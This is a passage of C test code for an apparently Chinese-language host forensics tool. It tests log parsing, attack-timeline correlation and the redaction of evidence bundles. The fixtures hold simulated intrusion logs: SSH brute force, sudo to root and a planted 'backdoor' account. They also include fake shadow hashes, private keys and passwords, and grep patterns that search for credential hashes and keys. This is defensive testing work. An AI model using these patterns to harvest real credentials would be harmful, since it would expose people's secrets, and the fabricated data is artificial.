		else if (k == 1) fprintf(f, "%s host sshd[%d]: Accepted publickey for pake from 192.0.2.%d port %d ssh2: ED25519 SHA256:abc\n", ts, 1000 + i % 50, i % 20, 40000 + i % 2000);
		else if (k == 2) fprintf(f, "%s host sudo:     pake : TTY=pts/0 ; PWD=/home/pake ; USER=root ; COMMAND=/usr/bin/apt update\n", ts);
		else if (k == 3) fprintf(f, "%s host CRON[%d]: (root) CMD (cd / && run-parts --report /etc/cron.hourly)\n", ts, 3000 + i % 100);
		else if (k == 4) fprintf(f, "%s host kernel: [UFW BLOCK] IN=eth0 OUT= MAC=aa SRC=203.0.113.%d DST=10.0.0.5 LEN=60 PROTO=TCP SPT=4444 DPT=22\n", ts, i % 250);
		else if (k == 5) fprintf(f, "%s host systemd[1]: Started OpenBSD Secure Shell server.\n", ts);
		else if (k == 6) fprintf(f, "%s host kernel: [12345.678] Out of memory: Killed process %d (java) total-vm:1000kB\n", ts, 5000 + i % 100);
		else if (k == 7) fprintf(f, "%s host kernel: app[%d]: segfault at 0 ip 00007f sp 00007ffe error 4 in libc.so.6\n", ts, 6000 + i % 100);
		else if (k == 8) fprintf(f, "%s host useradd[%d]: new user: name=u%d, UID=100%d, GID=100%d, home=/home/u%d, shell=/bin/bash\n", ts, 7000 + i % 100, i % 30, i % 30, i % 30, i % 30);
		else fprintf(f, "%s host app[%d]: normal message number %d with some words\n", ts, 8000 + i % 100, i);
	}
	fclose(f);
}

static void write_journal_json(const char *path, time_t t0, int nlines)
{
	FILE *f = fopen(path, "w");
	for (int i = 0; i < nlines; i++) {
		unsigned long long us = ((unsigned long long)t0 + (unsigned long long)(nlines > 100000 ? i * 3 / 20 : i * 3)) * 1000000ull + 123456;
		int k = i % 10;
		const char *ident = "app", *msg = "normal message";
		char m[300];
		int prio = 6;
		if (k == 0) { ident = "sshd"; snprintf(m, sizeof m, "Failed password for invalid user root from 198.51.100.%d port %d ssh2", i % 200, 40000 + i % 2000); msg = m; prio = 5; }
		else if (k == 1) { ident = "sshd"; snprintf(m, sizeof m, "Accepted password for root from 192.0.2.%d port 22", i % 20); msg = m; }
		else if (k == 2) { ident = "sudo"; msg = "pake : TTY=pts/0 ; USER=root ; COMMAND=/bin/ls"; }
		else if (k == 3) { ident = "kernel"; snprintf(m, sizeof m, "Out of memory: Killed process %d (x)", i); msg = m; prio = 3; }
		else { snprintf(m, sizeof m, "line %d \\\"quoted\\\" and unicode \\u4e2d\\u6587 and tab\\there", i); msg = m; }
		fprintf(f, "{\"_BOOT_ID\":\"abc\",\"__REALTIME_TIMESTAMP\":\"%llu\",\"PRIORITY\":\"%d\",\"SYSLOG_IDENTIFIER\":\"%s\",\"_PID\":\"%d\",\"_HOSTNAME\":\"h\",\"_TRANSPORT\":\"syslog\",\"MESSAGE\":\"%s\",\"__CURSOR\":\"s=1;i=%d\"}\n", us, prio, ident, 100 + i % 300, msg, i);
	}
	fclose(f);
}

/* ---------------------------------------------------------------- 日誌檢視器 */
static void t_logs(void)
{
	SECTION("日誌：四種發行版的格式、分類、篩選與搜尋");
	char R[700], D[700];
	fresh("root-logs", R); fresh("doc-logs", D);
	setenv("POMELO_DOCTOR_ROOT", R, 1); setenv("POMELO_DOCTOR_DIR", D, 1);
	unsetenv("POMELO_INTR_JOURNAL");
	time_t now = time(NULL), t0 = now - 3 * 3600;
	char p[900];
	sh("mkdir -p %s/var/log", R);
	snprintf(p, sizeof p, "%s/var/log/auth.log", R); write_authlog(p, 1, t0, 200, 1);          /* Ubuntu 24.04：ISO */
	snprintf(p, sizeof p, "%s/var/log/secure", R); write_authlog(p, 0, t0, 200, 1);            /* Fedora／Rocky：傳統時間 */
	snprintf(p, sizeof p, "%s/var/log/syslog", R); write_authlog(p, 2, t0, 100, 1);            /* journalctl short-iso 風格 */
	snprintf(p, sizeof p, "%s/journal.json", T); write_journal_json(p, t0, 200);               /* Debian 13：journald JSON */
	snprintf(p, sizeof p, "%s/journal.json", T); setenv("POMELO_INTR_JOURNAL", p, 1);
	IFilter f; intr_filter_default(&f);
	f.from = now - 6 * 3600;
	IView *v = intr_view_new();
	static volatile int cancel, prog;
	CHECK(intr_view_load(v, &f, NULL, &cancel, &prog) == 0 && prog == 100);
	long total = intr_view_total(v);
	CHECK(total == 200 + 200 + 100 + 200);
	ISource src[LS_N]; int ns = intr_sources(src, LS_N);
	int have_auth = 0, have_jr = 0;
	for (int i = 0; i < ns; i++) { if (src[i].id == LS_AUTH && src[i].avail) have_auth = 1; if (src[i].id == LS_JOURNAL && src[i].avail) have_jr = 1; }
	CHECK(have_auth && have_jr);
	/* 時間排序 */
	long n = intr_view_filter(v, &f, NULL);
	CHECK(n == total);
	ILine l, l2;
	int sorted = 1;
	for (long i = 1; i < n && sorted; i++) { intr_view_line(v, i - 1, &l); intr_view_line(v, i, &l2); if (l.ts > l2.ts) sorted = 0; }
	CHECK(sorted);
	/* 分類 */
	int ev[EV_N]; long lv[3];
	intr_view_stats(v, ev, EV_N, lv);
	CHECK(ev[EV_FAIL_LOGIN] >= 70 && ev[EV_OK_LOGIN] > 50 && ev[EV_SUDO] > 50 && ev[EV_CRON] > 40 && ev[EV_FIREWALL] > 40 && ev[EV_SERVICE] > 30 && ev[EV_KERNEL] > 60 && ev[EV_SEGFAULT] > 40 && ev[EV_ACCOUNT] > 40 && ev[EV_SSHKEY] > 20);
	/* 篩選：只看失敗登入 */
	IFilter f2 = f;
	f2.security = 1; f2.ev_mask = EV_BIT(EV_FAIL_LOGIN);
	n = intr_view_filter(v, &f2, NULL);
	CHECK(n == ev[EV_FAIL_LOGIN]);
	int allfail = 1;
	for (long i = 0; i < n && i < 500; i++) { intr_view_line(v, i, &l); if (l.ev != EV_FAIL_LOGIN) allfail = 0; }
	CHECK(allfail);
	/* 等級 */
	f2 = f; f2.level_max = 0;
	long nerr = intr_view_filter(v, &f2, NULL);
	CHECK(nerr > 0 && nerr < total && nerr == lv[0]);
	/* 服務 */
	f2 = f; snprintf(f2.unit, sizeof f2.unit, "sudo");
	n = intr_view_filter(v, &f2, NULL);
	CHECK(n > 40);
	for (long i = 0; i < n && i < 200; i++) { intr_view_line(v, i, &l); if (strcmp(l.unit, "sudo")) { CHECK(0); break; } }
	/* 全文搜尋：多關鍵字（AND）、排除字、片語；不分大小寫 */
	f2 = f; snprintf(f2.text, sizeof f2.text, "failed password");
	long a = intr_view_filter(v, &f2, NULL);
	snprintf(f2.text, sizeof f2.text, "FAILED password 198.51.100.7");
	long b = intr_view_filter(v, &f2, NULL);
	snprintf(f2.text, sizeof f2.text, "failed password -198.51.100.7");
	long c2 = intr_view_filter(v, &f2, NULL);
	CHECK(a > 0 && b > 0 && b < a && b + c2 == a);
	snprintf(f2.text, sizeof f2.text, "\"invalid user admin3\"");
	long d = intr_view_filter(v, &f2, NULL);
	CHECK(d > 0 && d < a);
	snprintf(f2.text, sizeof f2.text, "((((.*)))) [a-z]+ \\\\");   /* 不是正規表示式：只當成普通字串，不會當掉也不會比對到 */
	CHECK(intr_view_filter(v, &f2, NULL) == 0);
	/* 時間範圍 */
	f2 = f; f2.from = t0 + 60; f2.until = t0 + 120;
	n = intr_view_filter(v, &f2, NULL);
	CHECK(n > 0 && n < 100);
	for (long i = 0; i < n; i++) { intr_view_line(v, i, &l); if (l.ts < f2.from || l.ts > f2.until) { CHECK(0); break; } }
	/* 解析欄位、row_of、find_time */
	n = intr_view_filter(v, &f, NULL);
	long row = intr_view_find_time(v, t0 + 300);
	intr_view_line(v, row, &l);
	CHECK(l.ts >= t0 + 300 && intr_view_row_of(v, l.idx) == row);
	IEvent e;
	intr_classify("sshd", "Failed password for invalid user admin3 from 198.51.100.7 port 40007 ssh2", &e);
	CHECK(e.ev == EV_FAIL_LOGIN && !strcmp(e.user, "admin3") && !strcmp(e.ip, "198.51.100.7") && !strcmp(e.method, "password"));
	intr_classify("sshd", "Accepted publickey for root from 192.0.2.5 port 22 ssh2", &e);
	CHECK(e.ev == EV_OK_LOGIN && e.root && !strcmp(e.ip, "192.0.2.5"));
	CHECK((intr_classify("sshd", "Accepted publickey for root from 192.0.2.5 port 22 ssh2", NULL) & EV_BIT(EV_SSHKEY)) != 0);
	CHECK((intr_classify("sudo", "pake : TTY=pts/0 ; USER=root ; COMMAND=/sbin/insmod x.ko", NULL) & (EV_BIT(EV_SUDO) | EV_BIT(EV_MODULE))) == (EV_BIT(EV_SUDO) | EV_BIT(EV_MODULE)));
	CHECK((intr_classify("passwd", "pam_unix(passwd:chauthtok): password changed for pake", NULL) & EV_BIT(EV_PASSWD)) != 0);
	CHECK((intr_classify("kernel", "[UFW BLOCK] IN=eth0 SRC=1.2.3.4 DST=5.6.7.8 PROTO=TCP DPT=22", NULL) & EV_BIT(EV_FIREWALL)) != 0);
	CHECK((intr_classify("dpkg", "install foo:amd64 <none> 1.0", NULL) & EV_BIT(EV_PKG)) != 0);
	CHECK(intr_classify("app", "hello world", NULL) == 0);
	/* 匯出（文字與 JSON、去識別化） */
	f2 = f; f2.security = 1; f2.ev_mask = EV_BIT(EV_FAIL_LOGIN) | EV_BIT(EV_OK_LOGIN);
	n = intr_view_filter(v, &f2, NULL);
	snprintf(p, sizeof p, "%s/export.txt", T);
	CHECK(intr_view_export(v, p, 0, 0, &f2, 0) == 0);
	char *t = slurp(p);
	CHECK(t && strstr(t, "# 主機醫生日誌匯出") && strstr(t, "198.51.100.") && strstr(t, "時間範圍"));
	free(t);
	snprintf(p, sizeof p, "%s/export-anon.txt", T);
	CHECK(intr_view_export(v, p, 0, 1, &f2, 0) == 0);
	t = slurp(p);
	CHECK(t && !strstr(t, "198.51.100.7 ") && strstr(t, "198.51.100.x") && strstr(t, "已去識別化") && strstr(t, "（使用者）") && !strstr(t, "admin3"));
	free(t);
	snprintf(p, sizeof p, "%s/export.json", T);
	CHECK(intr_view_export(v, p, 1, 0, &f2, 100) == 0);
	t = slurp(p);
	CHECK(t && t[0] == '{' && strstr(t, "\"lines\":[") && strstr(t, "\"count\":100"));
	free(t);
	/* 控制字元與壞 UTF-8 不會漏進顯示 */
	intr_view_free(v);

	SECTION("日誌：journald JSON（含中文、引號、跳脫）");
	v = intr_view_new();
	f = (IFilter){ 0 }; intr_filter_default(&f); f.from = now - 6 * 3600; f.src_mask = 1u << LS_JOURNAL;
	CHECK(intr_view_load(v, &f, NULL, &cancel, &prog) == 0 && intr_view_total(v) == 200);
	intr_view_filter(v, &f, NULL);
	int found = 0;
	for (long i = 0; i < intr_view_count(v); i++) { intr_view_line(v, i, &l); if (strstr(l.text, "\"quoted\"") && strstr(l.text, "中文") && strstr(l.text, "\there")) found = 1; }
	CHECK(found);
	intr_view_line(v, 0, &l);
	CHECK(l.unit[0] && strstr(l.text, l.unit) == l.text);   /* 正規化成「程式[PID]: 訊息」 */
	intr_view_free(v);

	SECTION("日誌：wtmp／btmp（我們自己解析二進位）");
	v = intr_view_new();
	{
		unsigned char buf2[UT * 3];
		const unsigned char ip[4] = { 203, 0, 113, 77 };
		ut_rec(buf2, 0, 7, 11, "pts/0", "root", "203.0.113.77", (uint32_t)(now - 600), ip);
		ut_rec(buf2 + UT, 0, 7, 12, "ssh:notty", "admin", "203.0.113.78", (uint32_t)(now - 500), NULL);
		ut_rec(buf2 + UT * 2, 0, 7, 13, "ssh:notty", "test", "203.0.113.78", (uint32_t)(now - 400), NULL);
		snprintf(p, sizeof p, "%s/var/log/wtmp", R);
		FILE *fw = fopen(p, "wb"); fwrite(buf2, 1, UT, fw); fclose(fw);
		snprintf(p, sizeof p, "%s/var/log/btmp", R);
		fw = fopen(p, "wb"); fwrite(buf2 + UT, 1, UT * 2, fw); fclose(fw);
	}
	unsetenv("POMELO_INTR_JOURNAL");
	f = (IFilter){ 0 }; intr_filter_default(&f); f.from = now - 3600; f.src_mask = (1u << LS_WTMP) | (1u << LS_BTMP);
	CHECK(intr_view_load(v, &f, NULL, &cancel, &prog) == 0 && intr_view_total(v) == 3);
	intr_view_filter(v, &f, NULL);
	intr_view_line(v, 0, &l);
	printf("  wtmp 第 1 行：ts=%ld ev=%d mask=%x「%s」\n", (long)l.ts, l.ev, l.evmask, l.text);
	CHECK(l.ev == EV_OK_LOGIN && strstr(l.text, "root") && (l.evmask & 0x4000));
	intr_view_line(v, 1, &l);
	printf("  btmp 第 1 行：ts=%ld ev=%d mask=%x「%s」\n", (long)l.ts, l.ev, l.evmask, l.text);
	CHECK(l.ev == EV_FAIL_LOGIN && strstr(l.text, "admin"));
	intr_view_free(v);

	SECTION("日誌：畸形與隨機輸入（1 萬 2 千行文字、5 千行 JSON、各種長度），不當掉、不洩漏");
	srand(5);
	snprintf(p, sizeof p, "%s/var/log/auth.log", R);
	FILE *ff = fopen(p, "w");
	for (int i = 0; i < 12000; i++) {
		int len = rand() % 300, kind = rand() % 4;
		char line[400];
		if (kind == 0) { for (int k = 0; k < len; k++) line[k] = (char)(rand() % 256); line[len] = 0; for (int k = 0; k < len; k++) if (line[k] == '\n') line[k] = ' '; }
		else if (kind == 1) snprintf(line, sizeof line, "Nov %2d %02d:%02d:%02d host sshd[%d]: Failed password for %.*s from %d.%d.%d.%d", rand() % 40, rand() % 30, rand() % 70, rand() % 70, rand(), rand() % 50, "xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx", rand(), rand(), rand(), rand());
		else if (kind == 2) snprintf(line, sizeof line, "2026-%02d-%02dT%02d:%02d:%02d%s host x[%d]: %*s", rand() % 15, rand() % 35, rand() % 26, rand() % 62, rand() % 62, rand() % 2 ? "+08:00" : "Z", rand(), rand() % 100, "z");
		else { for (int k = 0; k < len && k < 390; k++) line[k] = "\"{}[]:,\\ ab12\xe4\xb8"[rand() % 16]; line[len < 390 ? len : 390] = 0; }
		fprintf(ff, "%s\n", line);
	}
	fclose(ff);
	snprintf(p, sizeof p, "%s/jfuzz.json", T);
	ff = fopen(p, "w");
	for (int i = 0; i < 5000; i++) {
		int kind = rand() % 5;
		if (kind == 0) fprintf(ff, "{\"__REALTIME_TIMESTAMP\":\"%d\",\"MESSAGE\":[72,105,0,200,300,-1],\"SYSLOG_IDENTIFIER\":\"x\"}\n", rand());
		else if (kind == 1) fprintf(ff, "{\"__REALTIME_TIMESTAMP\":\"17900000000000\",\"MESSAGE\":\"\\ud83d\\ude00 \\u00zz \\\\ \\\" end\\\"}\n");
		else if (kind == 2) { for (int k = 0; k < 100; k++) fputc("{}[]\":,\\ a1"[rand() % 11], ff); fputc('\n', ff); }
		else if (kind == 3) fprintf(ff, "{\"__REALTIME_TIMESTAMP\":\"1790000000000000\",\"MESSAGE\":\"ok %d\",\"PRIORITY\":\"abc\",\"_PID\":\"%d%d%d%d%d%d%d%d%d%d%d%d%d%d%d%d%d%d%d%d%d%d%d%d%d\"}\n", i, rand(), rand(), rand(), rand(), rand(), rand(), rand(), rand(), rand(), rand(), rand(), rand(), rand(), rand(), rand(), rand(), rand(), rand(), rand(), rand(), rand(), rand(), rand(), rand(), rand());
		else { int len = rand() % 200; for (int k = 0; k < len; k++) fputc(rand() % 256, ff); fputc('\n', ff); }
	}
	fclose(ff);
	setenv("POMELO_INTR_JOURNAL", p, 1);
	v = intr_view_new();
	f = (IFilter){ 0 }; intr_filter_default(&f); f.from = 0;
	CHECK(intr_view_load(v, &f, NULL, &cancel, &prog) == 0);
	n = intr_view_filter(v, &f, NULL);
	int bad = 0;
	for (long i = 0; i < n && i < 20000; i++) {
		if (intr_view_line(v, i, &l)) { bad++; continue; }
		if (strlen(l.text) >= sizeof l.text) bad++;
		for (const char *q = l.text; *q; q++) if ((unsigned char)*q < 0x20 && *q != '\t') { bad++; break; }
	}
	CHECK(bad == 0);
	/* 輸出一定是合法 UTF-8（壞位元組被換掉）：匯出成 JSON 後解析 */
	snprintf(p, sizeof p, "%s/fuzz-export.json", T);
	CHECK(intr_view_export(v, p, 1, 0, &f, 5000) == 0);
	t = slurp(p);
	CHECK(t != NULL);
	if (t) { size_t i = 0, inv = 0, L = strlen(t); while (i < L) { unsigned char c = (unsigned char)t[i]; int nb = c < 0x80 ? 1 : (c & 0xe0) == 0xc0 ? 2 : (c & 0xf0) == 0xe0 ? 3 : (c & 0xf8) == 0xf0 ? 4 : 0; if (!nb || i + (size_t)nb > L) { inv++; break; } for (int k = 1; k < nb; k++) if ((t[i + k] & 0xc0) != 0x80) inv++; i += (size_t)nb; } CHECK(inv == 0); free(t); }
	intr_view_free(v);
	printf("  日誌模糊測試完成（12000 行文字、5000 行 JSON）\n");
	unsetenv("POMELO_INTR_JOURNAL");

	SECTION("時間參數");
	time_t tt;
	CHECK(intr_parse_when("1h", now, &tt) && tt == now - 3600 && intr_parse_when("7d", now, &tt) && tt == now - 7 * 86400 && intr_parse_when("@1790000000", now, &tt) && tt == 1790000000);
	CHECK(intr_parse_when("2026-11-14 12:30", now, &tt) && intr_parse_when("today", now, &tt) && tt <= now && !intr_parse_when("abc", now, &tt) && !intr_parse_when("", now, &tt));
	unsetenv("POMELO_DOCTOR_ROOT"); unsetenv("POMELO_DOCTOR_DIR");
}

/* ---------------------------------------------------------------- 時間線 */
static void t_timeline(void)
{
	SECTION("事件時間線：關聯建議的準確度");
	char R[700], D[700];
	fresh("root-tl", R); fresh("doc-tl", D);
	setenv("POMELO_DOCTOR_ROOT", R, 1); setenv("POMELO_DOCTOR_DIR", D, 1);
	time_t base = time(NULL) - 2 * 3600;
	char p[900];
	sh("mkdir -p %s/var/log", R);
	snprintf(p, sizeof p, "%s/var/log/auth.log", R);
	FILE *f = fopen(p, "w");
	/* 情境：攻擊者 198.51.100.66 先暴力破解（10 次失敗），用 mallory 登入成功，sudo，新增帳號 backdoor，改 crontab */
	struct { int dt; const char *line; } ev[] = {
		{ 0, "sshd[900]: Failed password for root from 198.51.100.66 port 5000 ssh2" },
		{ 5, "sshd[901]: Failed password for root from 198.51.100.66 port 5001 ssh2" },
		{ 10, "sshd[902]: Failed password for mallory from 198.51.100.66 port 5002 ssh2" },
		{ 60, "sshd[903]: Accepted password for mallory from 198.51.100.66 port 5003 ssh2" },
		{ 90, "sudo:  mallory : TTY=pts/1 ; PWD=/home/mallory ; USER=root ; COMMAND=/usr/bin/su -" },
		{ 120, "useradd[910]: new user: name=backdoor, UID=1099, GID=1099, home=/home/backdoor, shell=/bin/bash" },
		{ 180, "CRON[911]: (mallory) REPLACE (mallory)" },
		{ 600, "sshd[950]: Accepted publickey for pake from 192.0.2.10 port 4000 ssh2: ED25519 SHA256:x" },      /* 無關：另一位使用者、另一個位址、10 分鐘後 */
		{ 150, "sshd[920]: Failed password for pake from 192.0.2.77 port 4001 ssh2" },                           /* 無關但時間相近 */
		{ 100, "sshd[921]: Failed password for oleg from 192.0.2.88 port 4002 ssh2" },
		{ 3000, "sshd[930]: Failed password for root from 198.51.100.66 port 5009 ssh2" },                       /* 同一 IP、但 50 分鐘後（超出視窗） */
	};
	/* 依時間排序輸出（auth.log 本來就是時間順序） */
	for (int pass = 0; pass < 2; pass++) { (void)pass; }
	int order[LEN(ev)];
	for (size_t i = 0; i < LEN(ev); i++) order[i] = (int)i;
	for (size_t i = 0; i < LEN(ev); i++) for (size_t j = i + 1; j < LEN(ev); j++) if (ev[order[j]].dt < ev[order[i]].dt) { int t = order[i]; order[i] = order[j]; order[j] = t; }
	for (size_t i = 0; i < LEN(ev); i++) {
		char ts[64];
		ts_str(base + ev[order[i]].dt, 1, ts, sizeof ts);
		fprintf(f, "%s host %s\n", ts, ev[order[i]].line);
	}
	fclose(f);
	IView *v = intr_view_new();
	IFilter fl; intr_filter_default(&fl); fl.from = base - 3600;
	static volatile int cancel, prog;
	intr_view_load(v, &fl, NULL, &cancel, &prog);
	intr_view_filter(v, &fl, NULL);
	/* 錨點：可疑的 crontab 修改（120 秒後的 useradd 也在其中） */
	long row = -1;
	for (long i = 0; i < intr_view_count(v); i++) { ILine l; intr_view_line(v, i, &l); if (strstr(l.text, "REPLACE (mallory)")) row = i; }
	CHECK(row >= 0);
	ILine l; intr_view_line(v, row, &l);
	TEvent an; tl_from_line(&l, &an);
	printf("  錨點：user=「%s」ev=%d 文字「%s」\n", an.user, an.ev, an.text);
	CHECK(!strcmp(an.user, "mallory") && (an.ev == EV_CRON || an.ev == EV_ACCOUNT));
	TEvent out[20]; int score[20];
	int n = tl_suggest(v, &an, 600, out, 20, score);
	CHECK(n >= 5);
	/* 前 5 名必須是攻擊者的事件（同一使用者 mallory 或同一 IP 198.51.100.66） */
	int rel = 0;
	for (int i = 0; i < 6 && i < n; i++) if (strstr(out[i].text, "mallory") || strstr(out[i].text, "198.51.100.66") || strstr(out[i].text, "backdoor")) rel++;
	CHECK(rel >= 5);
	/* 無關的事件（另一位使用者、另一個位址）分數要比相關的低，而且超過視窗的（50 分鐘後）不會出現 */
	for (int i = 0; i < n; i++) printf("    分數 %d  %s\n", score[i], out[i].text);
	int minrel = 1000, maxunrel = 0, far = 0;
	for (int i = 0; i < n; i++) {
		int isrel = strstr(out[i].text, "mallory") || strstr(out[i].text, "198.51.100.66");
		if (isrel && score[i] < minrel) minrel = score[i];
		if (!isrel && score[i] > maxunrel) maxunrel = score[i];
		if (strstr(out[i].text, "port 5009")) far = 1;
	}
	CHECK(minrel > maxunrel && !far);
	/* 加進時間線、儲存、讀回、敘述 */
	Timeline tl = { 0 };
	for (int i = 0; i < n; i++) tl_add(&tl, &out[i]);
	an.evidence = 1;
	snprintf(an.note, sizeof an.note, "可疑的 crontab 修改");
	int idx = tl_add(&tl, &an);
	CHECK(tl.n == n + 1 && tl.v[idx].evidence && tl_add(&tl, &an) == idx && tl.n == n + 1);   /* 相同的不重複 */
	int sorted = 1;
	for (int i = 1; i < tl.n; i++) if (tl.v[i].ts < tl.v[i - 1].ts) sorted = 0;
	CHECK(sorted);
	IFind fnd; memset(&fnd, 0, sizeof fnd);
	snprintf(fnd.title, sizeof fnd.title, "ld.so.preload 設了函式庫"); fnd.sev = DR_SEV_CRIT; fnd.when = base + 200;
	TEvent fe; tl_from_finding(&fnd, &fe);
	tl_add(&tl, &fe);
	CHECK(tl_save(&tl) == 0);
	Timeline tl2;
	CHECK(tl_load(&tl2) == tl.n && tl2.v[0].ts == tl.v[0].ts && tl2.v[0].sev == tl.v[0].sev);
	int ev_ok = 0;
	for (int i = 0; i < tl2.n; i++) if (tl2.v[i].evidence && strstr(tl2.v[i].note, "crontab")) ev_ok = 1;
	CHECK(ev_ok);
	char nar[2000];
	tl_narrative(&tl2, nar, sizeof nar);
	CHECK(strstr(nar, "可能的開始") && strstr(nar, "共 "));
	tl_free(&tl); tl_free(&tl2);
	tl_remove(&tl, 0);
	Timeline empty = { 0 };
	tl_narrative(&empty, nar, sizeof nar);
	CHECK(strstr(nar, "時間線還是空的"));
	intr_view_free(v);
	unsetenv("POMELO_DOCTOR_ROOT"); unsetenv("POMELO_DOCTOR_DIR");
}

/* ---------------------------------------------------------------- 證據包 */
static void t_evidence(void)
{
	SECTION("證據包：內容、雜湊驗證、不含密碼雜湊與私鑰");
	char R[700], D[700], O[700];
	fresh("root-ev", R); fresh("doc-ev", D); fresh("out-ev", O);
	sh("python3 %s/mkroot.py %s clean && python3 %s/mkroot.py %s infect", MK, R, MK, R);
	/* 在假根目錄放入「會洩漏」的內容：shadow（雜湊）、私鑰、含密碼的 cron 與指令列 */
	sh("printf 'root:$6$saltsalt$ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcd:19000:0:99999:7:::\\n' > %s/etc/shadow", R);
	sh("mkdir -p %s/home/pake/.ssh && printf -- '-----BEGIN OPENSSH PRIVATE KEY-----\\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmU\\n-----END OPENSSH PRIVATE KEY-----\\n' > %s/home/pake/.ssh/id_ed25519", R, R);
	sh("printf '* * * * * root /usr/bin/backup --password=SuperSecret123 --token=abc999tok\\n' > %s/etc/cron.d/withpw", R);
	sh("printf '$6$cronsalt$ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefgh\\n' >> %s/etc/cron.d/withpw", R);
	setenv("POMELO_DOCTOR_ROOT", R, 1); setenv("POMELO_DOCTOR_DIR", D, 1);
	static volatile int cancel;
	IOpts o = base_opts(&cancel);
	IResult r;
	intr_scan(&r, &o);
	Timeline tl = { 0 };
	TEvent e; memset(&e, 0, sizeof e);
	e.ts = time(NULL) - 100; e.sev = DR_SEV_MED; e.evidence = 1; snprintf(e.text, sizeof e.text, "sshd[1]: Accepted password for mallory from 198.51.100.66 password=hunter2hunter"); tl_add(&tl, &e);
	IEvid ev; memset(&ev, 0, sizeof ev);
	ev.outdir = O; ev.res = &r; ev.tl = &tl;
	int rc = intr_evidence_build(&ev);
	CHECK(rc == 0 && ev.out_path[0] && strlen(ev.sha256) == 64 && ev.nfiles >= 10);
	struct stat st;
	CHECK(!stat(ev.out_path, &st) && st.st_size > 1000 && (st.st_mode & 077) == 0);
	char shaf[900];
	snprintf(shaf, sizeof shaf, "%s.sha256", ev.out_path);
	char msg[300];
	CHECK(intr_evidence_verify(ev.out_path, shaf, msg, sizeof msg) == 0 && strstr(msg, "符合"));
	char *t = slurp(shaf);
	CHECK(t && !strncmp(t, ev.sha256, 64));
	free(t);
	/* 整包被改一個位元組：驗證失敗 */
	{
		char cp[900];
		snprintf(cp, sizeof cp, "%s/tampered.tar.gz", O);
		sh("cp %s %s && printf '\\377' | dd of=%s bs=1 seek=100 conv=notrunc 2>/dev/null", ev.out_path, cp, cp);
		char sf2[900];
		snprintf(sf2, sizeof sf2, "%s.sha256", cp);
		sh("cp %s %s", shaf, sf2);
		CHECK(intr_evidence_verify(cp, sf2, msg, sizeof msg) == 1 && strstr(msg, "不符合"));
	}
	/* 解開來檢查內容與機密 */
	char X[700];
	fresh("out-ev-x", X);
	sh("tar -xzf %s -C %s", ev.out_path, X);
	const char *must[] = { "README.txt", "intrusion.txt", "intrusion.json", "timeline.txt", "timeline.json", "logs-marked.txt", "processes-proc.txt", "connections-proc.txt", "modules.txt", "persistence.txt", "file-hashes.txt", "system.txt" };
	for (size_t i = 0; i < LEN(must); i++) { char fp[900]; snprintf(fp, sizeof fp, "%s/%s", X, must[i]); CHECK(!stat(fp, &st)); }
	char cmd[1800];
	/* grep 驗證：沒有 crypt 雜湊、私鑰、密碼、權杖 */
	snprintf(cmd, sizeof cmd, "grep -rEl '\\$(1|5|6|y|2[aby]|7)\\$[A-Za-z0-9./$]{8,}' %s > %s/g1.txt; test ! -s %s/g1.txt", X, T, T);
	CHECK(system(cmd) == 0);
	snprintf(cmd, sizeof cmd, "grep -rl 'PRIVATE KEY' %s > %s/g2.txt; test ! -s %s/g2.txt", X, T, T);
	CHECK(system(cmd) == 0);
	snprintf(cmd, sizeof cmd, "grep -rlE 'SuperSecret123|abc999tok|hunter2hunter|b3BlbnNzaC1rZXktdjEAAAAABG5vbmU' %s > %s/g3.txt; test ! -s %s/g3.txt", X, T, T);
	CHECK(system(cmd) == 0);
	snprintf(cmd, sizeof cmd, "grep -rl 'root:\\$' %s > %s/g4.txt; test ! -s %s/g4.txt", X, T, T);
	CHECK(system(cmd) == 0);
	/* 內容：README 說明檔案、提醒搬到外部媒體；時間線有證據標記；雜湊檔不含 shadow */
	char rp[900];
	snprintf(rp, sizeof rp, "%s/README.txt", X);
	t = slurp(rp);
	CHECK(t && strstr(t, "外部媒體") && strstr(t, "沒有") && strstr(t, "intrusion.txt") && strstr(t, "sha256sum -c") && strstr(t, "rootkit"));
	free(t);
	snprintf(rp, sizeof rp, "%s/file-hashes.txt", X);
	t = slurp(rp);
	CHECK(t && strstr(t, "/etc/passwd\tsha256=") && !strstr(t, "/etc/shadow\t") && strstr(t, "不收"));
	free(t);
	snprintf(rp, sizeof rp, "%s/timeline.txt", X);
	t = slurp(rp);
	CHECK(t && strstr(t, "[證據]") && strstr(t, "198.51.100.66"));
	free(t);
	snprintf(rp, sizeof rp, "%s/persistence.txt", X);
	t = slurp(rp);
	CHECK(t && strstr(t, "backdoor") && strstr(t, "backup"));
	free(t);
	/* 暫存的 staging 資料夾已清掉 */
	int leftovers = 0;
	DIR *d = opendir(O); struct dirent *de;
	while (d && (de = readdir(d))) if (de->d_name[0] == '.' && strstr(de->d_name, "staging")) leftovers++;
	if (d) closedir(d);
	CHECK(leftovers == 0);
	/* 輸入檢查：資料夾不存在 */
	IEvid ev2; memset(&ev2, 0, sizeof ev2);
	ev2.outdir = "/nonexistent-dir-xyz"; ev2.res = &r;
	CHECK(intr_evidence_build(&ev2) != 0 && ev2.msg[0]);
	/* 加密（gpg 存在時） */
	if (dr_have("gpg")) {
		IEvid ev3; memset(&ev3, 0, sizeof ev3);
		char gh[800];
		snprintf(gh, sizeof gh, "%s/gnupg", T);
		mkdir(gh, 0700);
		setenv("GNUPGHOME", gh, 1);
		ev3.outdir = O; ev3.res = &r; ev3.tl = &tl; ev3.passphrase = "pa55 phrase";
		sleep(1);   /* 檔名含秒，避免與前一個相同 */
		rc = intr_evidence_build(&ev3);
		CHECK(rc == 0 && strstr(ev3.out_path, ".gpg") && !access(ev3.out_path, F_OK));
		/* 明文那份已刪掉；用密碼解得開、解開後內容與整包一致 */
		char plain[900];
		snprintf(plain, sizeof plain, "%s", ev3.out_path);
		plain[strlen(plain) - 4] = 0;
		CHECK(access(plain, F_OK) != 0);
		snprintf(cmd, sizeof cmd, "echo 'pa55 phrase' | gpg --batch --yes --pinentry-mode loopback --passphrase-fd 0 -d %s 2>/dev/null | tar -tz | grep -q README.txt", ev3.out_path);
		CHECK(system(cmd) == 0);
